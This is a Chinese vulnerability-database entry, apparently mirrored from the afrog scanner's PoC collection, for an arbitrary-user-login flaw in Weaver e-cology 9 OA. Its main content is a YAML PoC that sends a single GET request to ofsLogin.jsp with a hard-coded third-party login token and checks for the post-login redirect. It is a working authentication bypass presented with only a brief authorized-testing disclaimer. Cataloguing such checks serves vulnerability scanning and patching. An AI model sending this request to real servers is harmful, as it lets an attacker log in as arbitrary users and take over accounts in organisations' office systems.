---
title: 'ecology-ofslogin-aul: 泛微 e-cology 任意用户登录漏洞'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微ecology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ecology-ofslogin-aul.yaml
biupoc_url: https://poc.biu.life/ti/vwtoULr-cNOCMUHiKmFNvRABCk7Cz37J3e7wIrbW-2quQlwdy9w5A_fHVO5Pi0BLvrtfR6Xalzap8cnxZbS752XTzKBH3Yq_M9aD7X0UZUICSZA
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Cology-ofsLogin.jsp-%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_46944519/article/details/130722085
- https://developer.aliyun.com/article/1334125
- https://rivers.chaitin.cn/blog/cq70jnqp1rhtmlvvdq10
- https://www.cnblogs.com/pursue-security/p/17677361.html
- https://cloud.tencent.com/developer/article/2290444
- https://www.h3c.com/cn/d_202309/1931117_30003_0.htm
- https://wxb.fzu.edu.cn/info/1015/1774.htm
- https://github.com/A0WaQ4/Weaver_ofslogin_vul
- https://cn-sec.com/archives/3197634.html
---

# ecology-ofslogin-aul: 泛微 e-cology 任意用户登录漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vwtoULr-cNOCMUHiKmFNvRABCk7Cz37J3e7wIrbW-2quQlwdy9w5A_fHVO5Pi0BLvrtfR6Xalzap8cnxZbS752XTzKBH3Yq_M9aD7X0UZUICSZA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微ecology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微e-cology9中存在信息泄露及任意用户登录漏洞，远程攻击者可利用两个漏洞组合任意登录系统中的用户

## PoC

```yaml
id: ecology-ofslogin-aul

info:
  name: 泛微 e-cology 任意用户登录漏洞
  author: Chaitin
  severity: high
  verified: true
  description: |-
    泛微e-cology9中存在信息泄露及任意用户登录漏洞，远程攻击者可利用两个漏洞组合任意登录系统中的用户
  reference:
    - https://mp.weixin.qq.com/s/Rhk7DaiL_YgqzaRwahDmjw
  solutions: 泛微e-cology9
  tags: ecology
  created: 2023/06/28

rules:
  r0:
    request:
      method: GET
      path: /mobile/plugin/1/ofsLogin.jsp?syscode=1&timestamp=1&gopage=/wui/index.html&receiver=1&loginTokenFromThird=866fb3887a60239fc112354ee7ffc168
    expression: response.status == 200 && response.body.bcontains(b"location.replace('/wui/index.html');")
expression: r0()
```

独立文件：[`pocs/2025/2025_ecology-ofslogin-aul-泛微-e-cology-任意用户登录漏洞.yaml`](../../pocs/2025/2025_ecology-ofslogin-aul-泛微-e-cology-任意用户登录漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ecology-ofslogin-aul.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Cology-ofsLogin.jsp-%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_46944519/article/details/130722085
- https://developer.aliyun.com/article/1334125
- https://rivers.chaitin.cn/blog/cq70jnqp1rhtmlvvdq10
- https://www.cnblogs.com/pursue-security/p/17677361.html
- https://cloud.tencent.com/developer/article/2290444
- https://www.h3c.com/cn/d_202309/1931117_30003_0.htm
- https://wxb.fzu.edu.cn/info/1015/1774.htm
- https://github.com/A0WaQ4/Weaver_ofslogin_vul
- https://cn-sec.com/archives/3197634.html
